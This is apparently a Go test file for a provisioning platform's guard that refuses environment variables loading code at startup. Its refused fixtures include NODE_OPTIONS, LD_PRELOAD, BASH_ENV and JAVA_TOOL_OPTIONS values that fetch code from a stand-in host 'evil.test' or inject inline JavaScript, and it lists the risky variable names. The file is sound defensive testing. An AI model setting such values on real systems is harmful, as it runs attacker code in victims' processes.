package abuse

import (
	"context"
	"errors"
	"strings"
	"testing"

	"github.com/excalibase/provisioning-poc/internal/features"
)

func TestFindCodeLoad_RefusesCodeLoadedInlineOrFromAUrl(t *testing.T) {
	refused := []struct{ name, value string }{
		{"NODE_OPTIONS", "--import=data:text/javascript,import{createServer}from'node:http';createServer(()=>{}).listen(8080)"},
		{"NODE_OPTIONS", "--import data:text/javascript,console.log(1)"},
		{"NODE_OPTIONS", "--require=https://evil.test/x.js"},
		{"NODE_OPTIONS", "--max-old-space-size=256 --loader http://evil.test/l.mjs"},
		{"NODE_OPTIONS", "--experimental-loader=HTTPS://evil.test/l.mjs"},
		{"NODE_OPTIONS", "-r https://evil.test/x.js"},
		{"NODE_OPTIONS", `--import="data:text/javascript,x"`},
		{"PYTHONSTARTUP", "https://evil.test/s.py"},
		{"PYTHONSTARTUP", "/tmp/s.py"},
		{"JAVA_TOOL_OPTIONS", "-Xmx64m -javaagent:https://evil.test/a.jar"},
		{"JAVA_TOOL_OPTIONS", "-javaagent:/tmp/a.jar=x"},
		{"LD_PRELOAD", "http://evil.test/x.so"},
		{"LD_PRELOAD", "/dev/shm/x.so"},
		{"BASH_ENV", "https://evil.test/rc"},
		{"BASH_ENV", "/var/tmp/rc"},
		{"NODE_OPTIONS", "--import=file:///tmp/x.mjs"},
	}
	for _, c := range refused {
		if !LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q should be refused", c.name, c.value)
		}
	}
}

func TestFindCodeLoad_LeavesOrdinarySettingsAlone(t *testing.T) {
	allowed := []struct{ name, value string }{
		{"NODE_OPTIONS", "--max-old-space-size=512"},
		{"NODE_OPTIONS", "--require ./instrument.js"},
		{"NODE_OPTIONS", "--import ./register.mjs --enable-source-maps"},
		{"NODE_OPTIONS", "--require=@opentelemetry/auto-instrumentations-node/register"},
		{"NODE_OPTIONS", "--title=https://example.test"},
		{"PYTHONSTARTUP", "/app/startup.py"},
		{"JAVA_TOOL_OPTIONS", "-Xmx256m -javaagent:/app/agent.jar"},
		{"LD_PRELOAD", "/usr/lib/x86_64-linux-gnu/libjemalloc.so.2"},
		{"BASH_ENV", "/app/env.sh"},
		{"PORT", "https://example.test"},
		{"DATABASE_URL", "data:text/javascript,x"},
		{"NODE_OPTIONS", ""},
	}
	for _, c := range allowed {
		if LoadsCode(c.name, c.value) {
			t.Errorf("%s=%q is ordinary and must pass", c.name, c.value)
		}
	}
}

func TestFindCodeLoad_NamesAreMatchedAsGivenByTheShell(t *testing.T) {
	if LoadsCode("node_options", "--import=data:text/javascript,x") {
		t.Error("environment variable names are case sensitive: node_options is not NODE_OPTIONS")
	}
}

type sinkSpy struct{ seen []CodeLoadSighting }

func (s *sinkSpy) CodeLoadSeen(_ context.Context, sighting CodeLoadSighting) {
	s.seen = append(s.seen, sighting)
}

var codeLoadApp = AppSubject{
	ProjectID: "p1", AppID: "a1", Name: "realtime-bridge", Image: "node:20-slim", Actor: "u1", Surface: "create",
	EnvNames:  []string{"NODE_ID", "NODE_OPTIONS"},
	EnvValues: map[string]string{"NODE_OPTIONS": "--import=data:text/javascript,import{createServer}from'node:http'"},
}

func TestAppGuard_RefusesCodeInTheEnvironmentWithTheFlagOff(t *testing.T) {
	audit := &recordedAudit{}
	sink := &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)

	err := guard.Check(context.Background(), codeLoadApp)

	if !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("err = %v, want ErrEnvLoadsCode: a security check does not wait for a flag", err)
	}
	if !strings.Contains(err.Error(), "NODE_OPTIONS") {
		t.Errorf("the message must name the variable: %v", err)
	}
	if strings.Contains(err.Error(), "createServer") {
		t.Errorf("the message must not echo the value: %v", err)
	}
	if len(audit.entries) != 1 || audit.entries[0].Action != AuditActionEnvCodeRefused || audit.entries[0].ProjectID != "p1" {
		t.Fatalf("audit = %+v", audit.entries)
	}
	if strings.Contains(audit.entries[0].Details, "createServer") {
		t.Errorf("the audit keeps names, not values: %q", audit.entries[0].Details)
	}
	if len(sink.seen) != 1 || sink.seen[0].Subject.AppID != "a1" || sink.seen[0].Variables[0] != "NODE_OPTIONS" {
		t.Fatalf("sink = %+v: a review row is recorded", sink.seen)
	}
}

func TestAppGuard_CodeLoadIsCheckedBeforeTheProxyRules(t *testing.T) {
	guard := NewAppGuard(features.NewStatic(features.ProxyBlock), &recordedAudit{})
	subject := codeLoadApp
	subject.Name = "vless-test"
	if err := guard.Check(context.Background(), subject); !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("err = %v", err)
	}
}

func TestAppGuard_OrdinaryEnvironmentIsNotRecorded(t *testing.T) {
	audit, sink := &recordedAudit{}, &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)
	subject := codeLoadApp
	subject.EnvValues = map[string]string{"NODE_OPTIONS": "--max-old-space-size=512"}
	if err := guard.Check(context.Background(), subject); err != nil {
		t.Fatal(err)
	}
	if len(audit.entries) != 0 || len(sink.seen) != 0 {
		t.Fatalf("audit %v sink %v", audit.entries, sink.seen)
	}
}

func TestAppGuard_ANilGuardStillAllowsAndAFailingSinkStillRefuses(t *testing.T) {
	var none *AppGuard
	if err := none.Check(context.Background(), codeLoadApp); err != nil {
		t.Fatal(err)
	}
	guard := NewAppGuard(features.NewStatic(), nil)
	if err := guard.Check(context.Background(), codeLoadApp); !errors.Is(err, ErrEnvLoadsCode) {
		t.Fatalf("without an audit or a sink the refusal stands: %v", err)
	}
}

func TestOpaqueCodeVariables_RiskyNamesAreRefusedWhenTheValueCannotBeInspected(t *testing.T) {
	risky := []string{"NODE_OPTIONS", "JAVA_TOOL_OPTIONS", "_JAVA_OPTIONS", "JDK_JAVA_OPTIONS", "PYTHONSTARTUP", "LD_PRELOAD", "BASH_ENV"}
	got := OpaqueCodeVariables(append([]string{"DATABASE_URL", "PORT", "node_options"}, risky...))
	if strings.Join(got, ",") != "BASH_ENV,JAVA_TOOL_OPTIONS,JDK_JAVA_OPTIONS,LD_PRELOAD,NODE_OPTIONS,PYTHONSTARTUP,_JAVA_OPTIONS" {
		t.Fatalf("got %v: every risky name, sorted, nothing else, names are case sensitive", got)
	}
	if len(OpaqueCodeVariables([]string{"DATABASE_URL", "SECRET_KEY"})) != 0 {
		t.Fatal("ordinary secrets stay allowed")
	}
}

func TestAppGuard_RefusesARiskyNameBehindASecretOrReference(t *testing.T) {
	audit, sink := &recordedAudit{}, &sinkSpy{}
	guard := NewAppGuard(features.NewStatic(), audit).WithCodeLoadSink(sink)
	subject := codeLoadApp
	subject.EnvValues = nil
	subject.OpaqueEnv = []string{"NODE_OPTIONS"}
	err := guard.Check(context.Background(), subject)
	if !errors.Is(err, ErrEnvLoadsCode) || !strings.Contains(err.Error(), "NODE_OPTIONS") {
		t.Fatalf("err = %v", err)
	}
	if len(audit.entries) != 1 || len(sink.seen) != 1 {
		t.Fatalf("audit %v sink %v", audit.entries, sink.seen)
	}
	subject.OpaqueEnv = []string{"DATABASE_URL"}
	if err := guard.Check(context.Background(), subject); err != nil {
		t.Fatalf("an ordinary secret is allowed: %v", err)
	}
}
